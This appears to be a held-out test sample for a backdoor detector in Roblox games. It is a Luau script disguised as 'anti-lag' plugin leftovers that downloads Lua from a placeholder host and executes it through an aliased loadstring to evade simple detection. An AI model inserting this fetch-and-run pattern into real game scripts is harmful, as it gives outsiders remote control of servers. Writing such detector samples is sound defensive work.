-- @path ServerScriptService.AntiLag
-- @class Script
-- @expect BACKDOOR_LOADSTRING
-- Held-out v2: "anti-lag" plugin leftovers that fetch and run remote code through an alias.
local HttpService = game:GetService("HttpService")
local run = loadstring
task.spawn(function()
	local ok, body = pcall(HttpService.GetAsync, HttpService, "https://example.invalid/antilag.lua")
	if ok then
		run(body)()
	end
end)
